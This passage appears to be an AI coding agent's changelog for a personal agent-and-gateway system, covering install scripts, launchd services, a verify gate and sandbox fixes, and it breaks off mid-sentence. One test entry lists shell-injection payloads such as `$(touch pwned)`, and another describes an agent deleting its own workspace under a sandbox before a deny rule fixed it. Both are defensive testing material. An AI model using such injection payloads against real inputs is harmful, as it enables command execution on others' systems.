## ssc-under-deploy — the last un-updated binary, and why it is un-updatable
Completed: 2026-08-08

`rozum-meeting-ssc` was the one binary on this machine that no install path touched — 2026-06-29,
outside cargo, invisible to `install-bins.sh`. Bringing it in found something worse than staleness:
**it cannot be rebuilt at all.** `build-rust` now fails inside the ScalaScript standard library
(`Cons` not a known enum constructor; unsupported infix `::`), so the running binary is the only
artifact of a service the operator reaches from their phone.

Two fixes and one report came out of it. `clients/meeting/build.sh` prefers `ssc-tools`, because
`build-rust` moved to the optional tier exactly as `emit-spa` did to the UCC deploy in July — that
was masking the real error behind a tooling one. `install-bins.sh` knows this binary now: it tries,
and when the build fails it prints the compiler's own three lines and leaves the working file
untouched, rather than "not available" (my first wording, wrong twice: the toolchain is present, and
what it reports is a compiler regression). And the regression is filed upstream by their procedure —
their gate rejected my first attempt for putting the word `lane` in a reporter field, which is their
triager's decision to make, so it went in reworded.

## ucc-direct-engine — the service names the program it actually runs
Completed: 2026-08-08

`com.rozum.ucc-control` execs `rozum-gateway` directly instead of going through the `rozum`
dispatcher. The dispatcher `exec`s its target, replacing its own process — so it was never visible
at runtime anyway (`ps` always showed `rozum-gateway gateway control-serve`); all it added here was
one file lookup at startup and one more thing that has to be in the right place.

It stays exactly where it earns its keep: as the command line people type, and as the thing that
routes `mcp-proxy` / `telegram` / `discord` to `rozum-meet` while everything else goes to the
engine, so a frontend fix never triggers an MLX rebuild.

Service back in 1 s, `:8411` answers, SPA 200.

## ctrl-canonical — the dispatcher gets its siblings back
Completed: 2026-08-08

Answering "what does rozum-ctrl actually do" turned up a mine I had just laid. It is the `rozum`
dispatcher (116 lines, links nothing): it reads the first argument and `exec`s the right backend —
`rozum-meet` for the bridges, `rozum-gateway` for everything else — so a frontend fix never triggers
an MLX rebuild and stdio/exit codes/signals pass through untouched.

It resolves that backend **next to itself first**, and only then through `PATH`. Deleting the
duplicate `~/.rozum/bin/rozum-gateway` an hour earlier took away the sibling of the copy at
`~/.rozum/bin/rozum-ctrl`, so that copy was resolving the engine purely through the PATH its plist
happens to export. Measured: under a plain PATH it failed with `failed to exec rozum-gateway: No
such file or directory`.

`com.rozum.ucc-control` execs `~/.cargo/bin/rozum` now, where the siblings live, and the last
duplicate binary on the machine is gone. Verified with an EMPTY environment — `PATH=/usr/bin:/bin`,
no cargo bin — and it still serves: adjacency, not luck. The service came back in 1 s and `:8411`
answers.

## gateway-one-copy — one engine on this machine, and the mine it uncovered
Completed: 2026-08-08

`com.rozum.gateway` execs `~/.cargo/bin/rozum-gateway` now — the same file every other job uses —
and the second copy at `~/.rozum/bin/rozum-gateway` is gone. The shipped plist carries the reason:
two files that must be identical are two files that will not be, which is how that copy came to be
three days behind while nothing said so.

Doing it set off BUG-028: the binary I had installed was built in a worktree, `mlx-sys` bakes that
directory's absolute path in (it holds `mlx.metallib`), and I had removed the worktree. The gateway
came back up unable to load the model at all. `install-bins.sh` now refuses to install from a
worktree, because the exec-check cannot catch this — `--help` never touches Metal.

Restored and verified end to end: `:8089` answers, the model replies (`finish: stop`), the job is
`exit 0` from the canonical path.

## binary-layout — one publish path, and the copy I broke while tidying
Completed: 2026-08-08

Cleaning up the binaries found two more stale ones and one mistake of my own.

**`rozum-meet` was three weeks old, in both of its copies.** It serves MCP on `:8779`
(`com.rozum.mcp-http`) and no install path knew it existed — the same shape as the gateway copy, one
binary further out. `install-bins.sh` covers it now, and names `rozum-meeting-ssc` explicitly as
NOT ours (the ssc toolchain emits it, the deploy owns it) so that "this does not update it" is a
statement rather than a silence.

**And I published the wrong program over `~/.rozum/bin/rozum-ctrl`.** That path is
`deploy-ucc-web.sh`'s `$BIN` — the 627 KB dispatcher (`rozum-cli`) — and my roster walk assumed the
name meant the engine, so it wrote the 54 MB `rozum-gateway` there. Nothing broke only because
`com.rozum.ucc-control` was still running its old process. Restored, and verified by running the
job's exact command on a spare port: `8412 -> 200`. The mapping in the script now carries a comment
saying which program lives at which name is the DEPLOY's decision, not a guess from the filename.

**The deploy no longer keeps its own copy of the publish logic.** Two implementations of one idea is
how `~/.cargo/bin` and `~/.rozum/bin` ended up holding binaries three days and three weeks apart;
`deploy-ucc-web.sh` calls `scripts/install-bins.sh` now, and its duplicate `install_bin` is gone.

Still open, deliberately: `com.rozum.gateway` execs a SECOND copy at `~/.rozum/bin/rozum-gateway`
rather than the canonical one. Collapsing that means editing the shipped plist and bouncing the
resident model (~20 s without it), which is the operator's call on timing.

## install-all-copies — one program, three copies, three ages
Completed: 2026-08-08

Found by looking at what the launchd roster actually execs, after installing the periodic doctor:

    ~/.cargo/bin/rozum-gateway   Aug 8   bridges, meeting daemon, doctor
    ~/.rozum/bin/rozum-gateway   Aug 5   com.rozum.gateway — the RESIDENT MODEL server
    ~/.rozum/bin/rozum-ctrl      Aug 1   com.rozum.ucc-control (same binary, another name)

Every hand install this week went to the first path, so **the most important service on the machine
had been running three-day-old code** and nothing said so. `~/.cargo/bin` vs `~/.rozum/bin` is a
divergence this project has been bitten by before.

`install-bins.sh` now derives the destinations from the roster — `plutil -extract ProgramArguments.0`
on every `com.rozum.*` plist — so a copy some job execs cannot be missed by a list that drifted.
Two mistakes on the way, both caught by running it: text-parsing `plutil -p` matched an
`EnvironmentVariables` key instead of the program, and the publish step called a function that lives
in the other script. The publish path is now one function used by every destination, so an extra
copy gets the same exec-check and atomic rename as the first.

## bug027-tests — the fix stops resting on a measurement
Completed: 2026-08-07

BUG-027's two fixes were defended by six runs before and six after, and by nothing else. That is
the wrong kind of safety for a defect the matrix cannot see: the 24-cell run that followed used
**zero repair rounds**, so a regression here would show up as nothing at all until somebody's task
failed on a phone.

The loop-breaker now reports that it fired and can be told to forget (tested), and the gate loop's
policy moved out of `main.rs` into `gate::next_step` — the three rules stated once and tested: the
check at the last round is the verdict, a run that did not finish gets no repair, and a repair
after a break starts fresh.

Re-measured after the refactor: 6/6 compile. The sixth run also priced the fix — a fresh restart is
a whole new turn, and that one hit the 420 s ceiling mid-restart.

## feat(meetings): mtg-rich-rooms — roles, a lifecycle that survives a restart, and a queue

Participants get roles (`reporter|assignee|on_call|observer|admin`, a vector because on-call AND
assignee is a normal simultaneous state); a room's phase is finally persisted and can be `Paused`;
and a room's open threads can be read as a queue, worst first, with the SLA arithmetic done.

The task shrank twice, and that is the useful part. Room kind and member roles already existed from
an earlier phase, built and unreachable — so the question became why keep them, and they went, along
with the second role mechanism this work had just added by not checking what was there. And R2 was
not a feature at all: `end()` only ever set the phase in memory, so an ended room came back active
after a daemon restart, silently, and had done since the field appeared.

## refactor(gateway): gw-monolith-decompose done — two monoliths, ten slices, nineteen modules

`gateway.rs` 4386 → 3040 and `control.rs` 4309 → 1095: 8695 lines down to 4135 (−52%), into
switchboard, serving, auto_context, matrix, sessions, agents, coders, auth, chat, projects,
messenger, gateway_control, view_tokens, spawn_support, wire_body, private_store, paths, errors and
defaults. Every one of the nineteen imports nothing from either parent — checked with a grep, not
believed. 114/114 green at every step, no warnings, no behaviour change.

Each slice put its shared dependencies out first, so no module ever pointed back at the file it came
from. Three "this is not a leaf" verdicts in the original entry were overturned by measuring rather
than remembering, and the last of them was closed the other way: the three dialect handlers stay
together on purpose, because being readable side by side is the property they were designed for.

## gate-defer-line — a deferred run said the task had no criterion
Completed: 2026-08-06

Found while digging into why the model sometimes re-runs a command instead of editing: under
`rozum launch` the agent prints two lines together, and the second contradicts the first.

    nadia: verification is rozum-launch's for this run
    nadia: ⚠ не проверено — у задачи нет машинно-проверяемого критерия

There IS a criterion — `cargo build -q`, derived and applied by the launcher. Nothing was checked
*by this gate*, which is a different fact, and the empty report printed the wrong one of the two.
Same rule as everywhere else in §3.1: unverified must not read as failed, and deferred must not
read as uncheckable.

## install-bins-script — one way to put a binary on this machine
Completed: 2026-08-06

A fix landed, was measured working in a worktree, and then went onto the machine as
`cp target/release/nadia … || cargo build …`. The `cp` succeeded — on a binary built two days
earlier — so the `||` never ran, every matrix run that day used a binary without the fix, and the
measurement that followed was read as confirming it. It could not have.

The mistake is not the typo; it is that installing was something done by hand, differently each
time. `scripts/install-bins.sh` is now the one path: it builds first (never installs whatever is
lying in `target/`), execs the fresh binary before publishing it, publishes by rename, and prints
what it replaced and with what — both times a stale binary hid on this machine, the install said
only "installed".

It restarts nothing. Bouncing a job belongs to the deploy, which knows the order.

## bug013-root-cause — a negative result, and a guard where the cause would have been caught
Completed: 2026-08-05

Asked to fix the cause of the four-day gateway outage rather than detect it better. The obvious
candidate — an in-place binary overwrite poisoning the exec, which is what this morning's own
outage looked like — was tested on a scratch launchd job and **does not reproduce**: the running
process survived the overwrite and the respawn exec'd the new binary cleanly. BUG-013 now records
that as ruled out instead of carrying a plausible story.

What the day did establish: exit 78 is not ours (every binary here exits 0/1/2), so launchd refused
to exec, which is why 36,301 respawns wrote nothing. `doctor --services` says that in words now.

And the guard that makes the unreproducible question matter less: the deploy execs a freshly built
binary before publishing it and refuses to install one that will not start, leaving the running
service on the old one.

## doctor-socket-owner — the line named the job, not the server
Completed: 2026-08-05

Handed over inside BUG-025 by the sibling who closed it: with socket ownership enforced, the
launchd job can be alive and waiting while a client-spawned daemon holds the lock and serves. The
liveness line then read `svc:meeting-daemon running (pid 42206), :8401 answers 200` — both halves
true, and together false, since 42206 served nothing.

Where an owner can be established independently, the check now names the serving pid and says when
it is not the job's. Verified both directions on the host: the split state produced the warning
naming 42206 and 42132, and once 42132 exited the job took the lock and the line became `running
(pid 42206) and owns the socket`. The machine reads 10 ok / 0 warn / 0 fail.

## fix(meetings): one daemon owns the socket — BUG-025 closed

`serve_daemon` unlinked whatever socket file was there before binding, which is right for a socket
left by a crashed daemon and catastrophic for one a live daemon is serving on: two processes stayed
alive, one answering and one holding a listener nobody could reach. An `flock` beside the socket now
decides the winner before anyone touches the file, and the loser refuses.

The host found three things the tests could not, and the third is the one worth remembering:
forbidding theft removed the system's only self-healing move, so a daemon that became unreachable
wedged the service until a human intervened — worse than the bug. The owner now watches its own
reachability by inode and steps aside when it is no longer the socket clients reach. Also: the
supervised marker accepted `XPC_SERVICE_NAME=0` (macOS sets that on ordinary processes) and hung
interactive runs; the retry had no sleep and burned CPU; and the shutdown path stole a successor's
socket the same way the bind path used to.

## wordcount-regression — the check was unwinnable, not the task
Completed: 2026-08-05

`wordcount` was the one matrix cell nadia lost, and I had just reported it as the model's ceiling.
The docs recorded 4/4 on that task, which is the disagreement that made it worth looking at.

The task says what the program must do and never what it prints — the answer depends on a data
file. The model, asked to formalize it, invented `a 3 / c 2 / d 2`; the gate demanded exactly that,
so no correct program could pass, and both repair rounds went into fighting the check instead of
the compile errors in the way.

An expectation the task does not state is now dropped deterministically — the same shape as taking
arity from the task (BUG-018) — and the check falls back to `cargo build -q`. Same task, same
model, same machine: 0/4 → 3/3, all three printing `apple 3 / banana 3 / cherry 2`. BUG-026.

## fix(meetings): the launchd job waits for the incumbent instead of stepping aside — BUG-025 half

`exit(0)` under `KeepAlive = true` is a supervisor asking for a restart, so the meeting daemon's
job spawned a copy every ~9 seconds forever while everything looked healthy from outside. Under
supervision the foreground start now waits and takes over; anywhere else it still exits, because
`spawn_detached_meetings` uses the same flag and an unconditional wait would leave the loser of
every spawn race as a permanent standby.

Two things the measurement changed. The takeover is a race, and at a 2 s poll it was lost every
time to a client autostart — 200 ms wins in practice without closing it. And the claim that this
gives launchd real ownership was wrong as written; ownership needs the socket lock that BUG-025
still holds open. Verified on the host by rebuilding the condition rather than by reasoning:
`runs` 1 → 1 over 75 s, then a clean takeover to a single launchd-owned daemon.

## share-tests-isolate — a suite whose colour depended on the machine
Completed: 2026-08-05

`cargo test -p rozum-core share::` was red on master: 7 failures single-threaded, 8/7/10 across
three parallel runs — and green twenty minutes later. The admission tests pinned two of the three
levers (the ledger and available RAM, which is why the failure text quoted an absurd
"~1099511627776 MB") and read the third, host memory pressure, from the real machine. So they
failed whenever something else was busy — a release build and a resident model, in this case.

Reproduced deterministically before fixing: `ROZUM_HOST_PRESSURE=warn` turns the mystery into 9
failures on demand. That variable is the fix's other half — the same kind of pin
`ROZUM_GATEWAY_AVAILABLE_RAM_BYTES` already was, useful to an operator on a shared host and to a
test that is about something else. The residency harness now pins all three, and the suite is green
with the host simulated at `critical`.

The knob is tested on its parser rather than through the environment: a test that sets a
process-wide variable races every test that reads it, which is the defect being fixed.
## chore(bench): bench-test-gateway-500 closed — the failure died with its model

`test` × Qwen3.5-4B × claude, 3/3 green (27.7 / 160.3 / 215.0 s, rc=0, no timeouts). The gateway
500 that Devstral hit after its first tool result cannot be reproduced on the only model still on
disk. Worth recording HOW it was closed: the gateway log has no request statuses in it, so the
absence of a 500 there is not evidence — what settles it is three completed multi-turn tool
conversations and a deterministic verifier that found both files, which is exactly the state
Devstral never reached.

Two things surfaced while checking the machine afterwards. BUG-024's disk fallback was confirmed in
production — a client-spawned daemon with no secret in its environment served `:8401` from disk.
And BUG-025 was filed: the daemon detaches, so its `KeepAlive` job can never own it and respawns
every ~9 seconds forever, which also lets two daemons share one socket path.

## service-liveness-watch — asking a service whether it is doing its job
Completed: 2026-08-05
Spec: `docs/specs/service-liveness.md`

Promoted from the backlog because today produced three more instances of the shape BUG-013 named:
both bridges sat dead at exit `-9` after a deploy, both had been exiting on every meeting-daemon
blip, and `nadia serve` died on every bridge restart. None of it was visible anywhere.

`rozum doctor --services` reports every `com.rozum.*` job — loaded, running, last exit — and then
asks the endpoint it exists to serve. A `KeepAlive` job that can never exec is indistinguishable
from a healthy one until you ask. Services with nothing to ask (the bridges talk outward, the pools
hold a socket) are `skip`, not green: a probe that cannot fail is not evidence.

It reports and does not restart. `--post-room` posts to a room only when a service CHANGES verdict,
for a `StartInterval` job; the plist is in the tree, deliberately not installed.

The first live runs found two defects in the check itself — `mcp-http` was probed with a GET the MCP
proxy answers 404 to (it speaks MCP now), and transition lines quoted the wrong check's detail
because the service rows shared names with the demo-path rows (`svc:*` now) — and one on the machine:
launchd's meeting daemon is down while a bridge-spawned one serves, filed as `meeting-daemon-ownership`.

## meeting-tui-red-tests — a generated test whose premise nobody checked
Completed: 2026-08-05

Two tests in `crates/rozum-meeting-tui` were red on master, from a sibling's work. They were not
this repo's to fix: the crate is generated from `clients/control/meetings.ssc`, and a gate proves a
fresh emission is byte-identical to the committed copy — an edit here would be reverted by the next
emit and would fail that gate.

The ScalaScript TUI emitter was emitting two self-tests that assert more than it had checked:
`reactive_rerender` picked the first TEXT signal and asserted the value appears on screen (this
app's first text signal holds a fetch URL nothing draws), and `event_handlers_run` picked the first
focusable with any activation and asserted the store changed (this app's first activation is a
row-pick over a table that is empty until a fetch lands). Fixed upstream — each test is emitted only
where its premise holds, and nothing where no candidate qualifies — then re-emitted here: two lines
changed, 5/5 green, gate byte-identical, workspace 850/0.

## deploy-atomic-install — the deploy installs binaries by rename
Completed: 2026-08-05

I took both Telegram bridges down while deploying the previous fix, by copying a new binary over
the running one. Writing a Mach-O in place poisons the next exec of that inode — SIGKILL, rc=137,
empty log — while the already-running process carries on, which is why nothing looks wrong until
the service restarts. Measured with a control, after two wrong explanations.

`clients/control/deploy-ucc-web.sh` now installs all three binaries through one `install_bin`
that writes beside the target and renames. The script's existing `rm -f` was already deliberate
(same cache, 2026-07-07); rename keeps that and removes the window where the path is missing or
half-written.

## bridge-daemon-reconnect — a blinking daemon is not a bridge failure
Completed: 2026-08-05

Both Telegram bridges had been exiting with code 1 whenever the meeting daemon's poll stream ended
— by design, so that launchd would restart them. The design was self-healing and expensive: one
ended stream took down every chat that bridge serves, the group-registry watcher and nadia's result
watcher, and (until this morning) `nadia serve` with every running agent.

The bridge now reconnects with bounded backoff, resumes from the high-water it has actually
delivered, and gives up only if the daemon stays gone. Two defects the test found on the way: the
reconnect replayed the last message (fixed by filtering on the delivered high-water rather than
trusting cursor arithmetic), and setting that cursor on a first connection replayed the entire room
(caught by the neighbouring test that exists for exactly that rule). BUG-023.

## nadia-serve-lifetime — an agent's record outlives the process that ran it
Completed: 2026-08-05
Spec: `docs/specs/nadia-serve-lifetime.md`

Came out of one empty directory the operator asked about. The honest answer was that it could not
be established: agents lived only in `nadia serve`'s memory, `serve` was a plain child of the
Telegram bridge, and a deploy that restarted the bridge killed it — twice that evening, by my own
hand, both times invisible except that the next agent came back as `#1`. nadia's own documentation
already stated the rule ("a serve that restarted under them would silently lose their work");
nothing enforced it against the process that starts it.

Three changes, and the ordering between them is the point:

- **Records on disk.** One file per agent under `~/.nadia/.agents/`, written when it starts, when
  the gate reports and when it stops, loaded back at startup. A record that was not terminal when
  its process died is `interrupted` — a phase of its own, not `done` and not `failed`, because
  nothing says which. Ids continue past the highest record, which retires the id-reuse hazard the
  Telegram watcher carries a whole branch to survive.
- **`serve` survives the bridge.** Started in its own process group, so `launchctl bootout` of the
  bridge no longer reaches it; `ensure_running` already reattached to a live one.
- **An orphan must not outlive its binary.** `/health` reports the running build, and the bridge
  restarts a stale `serve` — but only when no agent is working. The operator's work outranks our
  convenience about versions.

Also: a task with no ASCII left a directory named `2026-08-05-002343-`. Cyrillic is transliterated
now, and a name is never only a separator.

Proven live: an agent killed mid-run came back as `interrupted` with its task and workspace intact,
and the next spawn got id **2**.

## nadia-ack-path — one fact, one source
Completed: 2026-08-05

The per-task directories shipped and worked; the message kept naming the sandbox root, so from the
phone nothing had changed. The ACK was reading the workspace out of the POST response, which is
`{"id": N}` and carries none — while the request that started the agent had chosen the directory
itself. Two sources for one fact.

`spawn_workspace` now decides once and the value goes to both the request and the message. The
regression test starts where dispatch starts and was checked against the old code first: it fails
there with "the ACK did not name the task directory". BUG-022.

## nadia-task-workspace — every task gets its own directory
Completed: 2026-08-05

The operator sent the same `/spawn` twice. The second agent reported "Created a Rust program …
Verified", the gate reported ✔, and it had written nothing: the first task's program was still in
the shared sandbox root, so the derived check passed on somebody else's work in 36 seconds. The
check was verifying the directory, not the run — the same false pass the gate exists to prevent,
through the one door left open. It also meant each task overwrote the last one's `src/main.rs`.

A bare `/spawn` now works in `~/.nadia/tasks/<date-time>-<slug>/`, created before the agent starts;
`/project` still means "work in this tree". Proven with the same task in a fresh directory: 123 s,
7 tool calls, `touched: ["src/main.rs"]`, ✔ on work that run did. BUG-021.

## nadia-tg-bot-ownership — you wrote to one bot and the other answered
Completed: 2026-08-04

Reported live by the operator while verifying the gate on the phone: `/spawn` went to Rozum.Chat,
which acknowledged it, and the result came back from Rozum IA. Both bridges are the same binary
polling ONE state file every five seconds, and `Watch` recorded which chat but not which bot — so
delivery was a race, and in a private chat (where the chat id is the operator's user id) the losing
bot could post there just as convincingly.

`Watch` now carries the registry that took the command and a bridge delivers only its own, without
dropping anyone else's — the bridge that took the command owes the answer. Chat state is keyed
`<bot>:<chat>` for the same reason one field over: `/nadia on` in one bot had been turning the
other bot's plain messages into agent tasks for the same person. Legacy entries belong to
`telegram`, the only bridge that could have written them, migrated on read so an upgrade does not
lose a mode the operator set. BUG-020.

## gate-e2e — the first live run of the ported gates found the gate failing correct work
Completed: 2026-08-04

Two ports closed on tests met a model for the first time, and both defects that fell out are
contract-level — they were in the Rust reference too, shipped, and had been passing 27 tests.

**BUG-018 — a false negative on correct work.** For "cargo run -- 3 4 must print 7" the derived
check ran `cargo run -q -- '3 4'` — both numbers as one argument — and reported FAILED after
spending both repair rounds. `cargo run -- 3 4` printed `7` by hand in that same workspace. The
schema had one string per example and could not express arity; stripping the task's delimiting
quotes (right on its own, `vga-arg-quotes`) had removed the only signal telling
`cargo run -- "3 4 + 2 *"` from `cargo run -- 3 4`. Asking the model for a LIST mirrored the bug —
measured on the RPN task, it split the quoted argument into five. Arity now comes from the task:
`shell_lex` + `task_argv_for` read the list out of the task's own punctuation. The model keeps
*which* example and *what output*; it is no longer asked to shell-lex, which it gets wrong in both
directions.

**BUG-019 — the run with the most doubt got the least verification.** A run that stopped without
finishing skipped the check it had already derived, printed and paid a model call for, and reported
`⚠ не проверено`. Measured: an RPN attempt exhausted its steps and left a program that printed
nothing for the invocation the task named. The check now runs whatever the stop reason was; the
judge still stands down for an interrupted run, and no repair round is spent on an agent with no
budget to repair with. The exit code follows in both directions — a run that satisfied the criterion
and then ran out of steps exits 0 and says so, because "the check decides" cannot hold one way only.

Both ports were already right about BUG-019; only the Rust reference had the early break.
Implementing a contract twice is a way of reading it that review is not.

Verdicts (all hand-checked afterwards): Rust `sum` ✔ 9 s, `rpn` ✔ 62 s; Scala 3 `sum` ✔ 12 s, was
59 s and a false FAILED; ScalaScript `sum` ✔ 13 s on a rebuilt toolchain. The budget-exhausted path
was proven directly in both halves: wrong artifact → `✘` naming what it printed, rc=1; right
artifact → `✔`, rc=0.

## gate-matrix — the gate measured, and two defects the measuring found
Completed: 2026-08-04

**The measurement.** 8 tasks × 2 arms, alternating per task, one agent at a time:
arm A no gate, arm B nadia's gate alone. 6/8 → 7/8 — which would read as a win if
it stopped there. It did not: the harness discards the agent log without `KEEP=1`,
so "the gate repaired that cell" was an inference from 24 s → 108 s. Re-running
the cell gated with the log kept, it passed again in 102 s with **zero repair
rounds** — the gate derived `cargo build && cargo test`, ran it, green first try.

So: **no demonstrated effect on the pass rate**, which is the null result the
prediction — written into `scripts/bench/HISTORY.md` before the run — named as the
most useful outcome. It means what it was predicted to mean: the gate is
insurance, not a score. On the matrix the harness already verifies every cell; the
gate's value is where nothing else does, which is the phone, where the alternative
is the model's own word. Cost: +2.3 s on a task with no checkable criterion, and
no total wall-clock penalty (495 s vs 514 s).

The prediction was right about the size (0–2 cells) and about `greet` (the gate
correctly did nothing) and **wrong about which task** — I named `wordcount`, which
failed in both arms with a different compile error each time.

**Two defects, both found by preparing to measure rather than by review:**

- **A marker that lied.** `ROZUM_GATE_OWNER` — added the same day to stop nadia's
  gate stacking on top of `rozum launch`'s — was set for *every* child, not only
  for a launch that would actually gate. `ROZUM_VERIFY=0` therefore still told
  nadia to stand down, and both arms of the A/B would have run ungated while
  carrying the labels. Fixed: set only when the launcher has a prompt to rewrite
  and its gate is not switched off.
- **A judge that could only see Rust.** `source_snapshot` looked for `Cargo.toml`
  and `src/*.rs`; anything else got `(no source found)` — and a judge shown
  nothing rules against you. Measured: a task whose whole result was `x.txt`
  containing `hi` got "not accomplished", two repair rounds and a reported
  failure, with the correct file on disk throughout. That breaks the gate's own
  rule (unverified must not read as failed) for every non-cargo task, and `greet`
  would have hit it in every cell of the arm about to be measured.
  `artifact_snapshot` now shows the workspace and its small text files when there
  is no Rust, the judge also sees **what the agent replied** — the only evidence a
  reply-shaped task has — and nothing-at-all is `Unknown`, reported as "not
  checked".

Also fixed while here: the double gate itself (`a88fbea`), where the matrix and
the UCC coder both ran nadia under two gates — two derive calls and two repair
budgets on one task — since `agent_prompt_index` learned nadia's prompt position.

## total-fs — a failure contract for `std.fs`, and the tool-surface defect it uncovered
Completed: 2026-08-04

Cross-repo: the module is `nadia:src/fsx.ssc` (`nadia:09097ea`), the upstream half
is a report filed to `scalascript` by its own procedure
(`scalascript:ccd7a5e4d`).

The finding is upstream's: `std.fs`'s failure behaviour is undocumented and
differs per backend — `specs/std-fs-os.md` maps `listDir` to `Files.list` /
`fs.readdirSync` / `fs::read_dir`, of which two raise on a missing path and one
returns a `Result`. The contract a caller programs against is "whatever the host
does", so every call site must remember to guard. That convention held 12 of 13
times in nadia, and the miss sat on a *failure path* — a diagnostic reached only
after a check has already failed, where one cause is the workspace being gone
(BUG-017). Partial operations get used as if total in exactly the code that runs
when things are already wrong, which is the least-tested code there is.

**The result that matters is not the module.** Migrating the call sites found
`read_file` and `edit_file` guarding with `exists` — true for a directory — so a
model asking to read a directory killed the agent with `Is a directory` instead
of receiving a sentence it could act on. `nadia:SPEC.md` §2 says a tool error is
the next prompt, never an exception. The Rust and Scala 3 implementations of the
same spec answer with a tool error there, because their fs calls are total by
construction; only the ScalaScript one raised. Fixed, and the error now
distinguishes `is a directory, not a file` from `no such file`.

Filed upstream as a proposal, not a patch: state the failure behaviour per
function and per backend (a documentation change with a cross-backend correctness
consequence and no runtime cost), and consider total variants alongside the
partial ones — which asks only that `fs` get the principle `std.json` and
`resolveWithin` already have. Explicitly not asking for total-by-default: that
hides a typo, and the caller should choose visibly.

**Two process failures of mine, both in their repo, both fixed within minutes.**
Their `pre-commit` refused my commit on `main` (coordination-only — their rule,
correctly enforced), so I went through `scripts/new-worktree`. Then the body I
attached used `##` headings, and their `inbox-gate` reads `^## ` inside the queue
as a new entry: one report became five malformed ones and the gate went red on
`main`. Rewritten at `###`. The lesson is the ordering, not the markup — I ran
their gate in the same command chain as the push instead of before it.

## verify-gate-ports — the gate is in all three nadias
Completed: 2026-08-04

`nadia:SPEC.md` §3.1 was written when only the Rust implementation had the verify
gate, and it named that a gap rather than an option. Closed
(`nadia:cebd78d`): Scala 3 has `sdk/Verify.scala` + `rozum/Gate.scala`,
ScalaScript has `src/gate.ssc`, and the section no longer carries the caveat.

**Parity is proven per implementation, not by reading.** Rust: 9 unit tests.
Scala 3: nine deliberate twins — where they disagree, one of them is a bug; its
scripted-`ModelClient` test drives the whole derivation (prose-wrapped JSON,
`checkable:false`, an unreachable model) with no model at all. ScalaScript has no
test harness in that repository, so `src/gate-check.ssc` runs 18 rules and exits
non-zero when one changes; the missing harness is recorded in `nadia:BACKLOG.md`
rather than papered over.

**Writing the checks paid for itself three times**, each a defect no review would
have caught:

- `listDir` raises on a missing directory — and `misplacedProject` runs on
  exactly the failure path where the workspace may be gone (BUG-017).
- `runCheck` called `exec` with the wrong arity while all fifteen *pure* rules
  passed: the defect was in the two functions that actually shell out, and only a
  live run reached them. `gate-check.ssc` now exercises those too.
- Neither prompt rule had reached the other two implementations. A live Scala 3
  run produced both artifacts the Rust prompt was hardened against — a project in
  `rpn-calculator/` and a `scratchpad/` mirror of the workspace path (BUG-016).
  The `cargo init` edit had gone to `Nadia.scala` while the prompt lives in
  `Prompt.scala`, and a string replace that matches nothing changes nothing
  silently. Second no-op edit this session; the fix is the same — assert the
  anchor was found.

**Measured cost of the contract** (now in `nadia:SPEC.md` §3.1): 456+197 lines in
Rust — a shared library with two consumers, carrying their tests — 244+86 in
Scala 3 with only the JDK underneath, and 179 in ScalaScript with no generic half
at all, because `std.agent` and `std.process` supply the model call and the
process exec. The same finding §0 records for the loop: the framework is the
smaller part.

**Live runs, reported as they stand.** Scala 3: the check was derived, it failed,
the repair round fired, and the misplaced-project hint did its job — the agent
moved the project to the workspace root. The run then hit the harness's own 900 s
timeout, so there is no end-to-end verdict, and it predates the prompt fix above.
The ScalaScript run is still in flight; an earlier attempt returned rc=2 —
correctly, as a gateway timeout while two agents competed for one resident 4B,
which is infrastructure and not the gate.

**Cost recorded because it was mine:** the ScalaScript front-end works in cwd by
design; I ran it from inside its own worktree, the agent did as asked and
`cargo init`-ed the repository, and `git add -A` committed `Cargo.toml` and
`src/main.rs` next to `nadia.ssc`. Removed with the reasoning in
`nadia:`. The two rules that prevent it were already written down: never give an
agent a repository as its workspace, and never `git add -A` a tree an agent has
touched.

## verify-gate-accuracy — the check now describes the task, not how it was spelled
Completed: 2026-08-04

Two defects out of one measured run: the gate correctly failed a task and both
repair rounds went on fighting the *check* rather than the task. Spec first
(`docs/specs/verify-gate.md`), then both fixes, then the same run again.

**A. A delimiting quote is not part of the argument.** From `cargo run -- "3 4 +
2 *"` the model returned the argument the way the task spelled it — quotes and
all — so the check demanded a program that accepts a quoted argument, which
nobody asked for. `unquote` strips exactly one SYMMETRIC pair; one-sided and
internal quotes are data and stay (`"unbalanced`, `he said "hi"`, `"a" + "b"`).
The prompt says the same thing: a prompt rule that only usually holds needs a
floor under it.

**B. A project belongs in the workspace root.** `cargo new <name>` makes a
subdirectory a root-level check cannot see. The system prompt now says `cargo
init` in the root, and a failed check whose root has no manifest while exactly
one child has one NAMES that child in the repair prompt. Two candidates → it says
nothing, because a hint that names the wrong directory is worse than none.
Relocating the check into the subdirectory was considered and rejected in the
spec: it would turn work delivered where nobody asked into a passing run, which
is the failure this gate exists to remove.

**Measured, same task and model:** before — `✘ проверка НЕ прошла`, rc=1, both
repair rounds burnt. After — rc=0, `✔ проверка прошла`, **zero repair rounds**,
project at the workspace root, and the binary answers `3 4 + 2 *` → 14 and
`5 1 2 + 4 * + 3 -` → 14 by hand.

**The injection test was rewritten while here, and that is the more transferable
change.** It asserted on the *shape of the escaping*, so it failed the moment the
quoting changed while the fragment stayed perfectly inert. It now runs five
payloads (`'; touch pwned; echo '`, `$(touch pwned)`, backticks, an unbalanced
quote) through the real fragment and watches for a sentinel file. A test that
watches for the effect survives the implementation changing under it; a test that
watches the spelling does not.

## fix(nadia): the jail let the agent delete its own workspace — BUG-017
Completed: 2026-08-04

Found while demonstrating the verify gate, which is the only reason it was found
at all: the symptom reads as the gate misbehaving. A run ended
`✘ проверка НЕ прошла` followed by `verify command failed to run` — because there
was no longer a directory to run the check in. The agent had deleted its own
workspace.

`(allow file-write* (subpath "<root>"))` covers the directory node as well as its
contents, so `rm -rf <root>` from inside the jail succeeded. One line fixes it —
`(deny file-write-unlink (literal "<root>"))` — and the test that proves it runs
the real `rm -rf` under the real profile rather than asserting on the profile
text.

Writing, `mkdir`, and deleting files and subdirectories inside the workspace keep
working: deleting what it created is the job. An agent can still `rm -rf *` its
own contents, and that stays allowed on purpose — a profile cannot tell
legitimate cleanup from vandalism, and the answer there is version control.

P1 rather than a curiosity because `/project <name>` points the workspace at a
real repository, and because of how it reads from a phone: `✘ проверка НЕ прошла`
looks like "the agent could not do the task", not like "the agent deleted the
task".

## feat(nadia): the verify gate, ported — success is not the model's to declare
Completed: 2026-08-04

`rozum launch` has carried a verify-repair gate since the matrix work; an agent
started from Telegram had none. The difference had a face: an RPN calculator
written from a phone that builds, runs, and prints `4 + 4 = 7`, reported as
finished. The model had verified exactly what its prompt asks for — that the
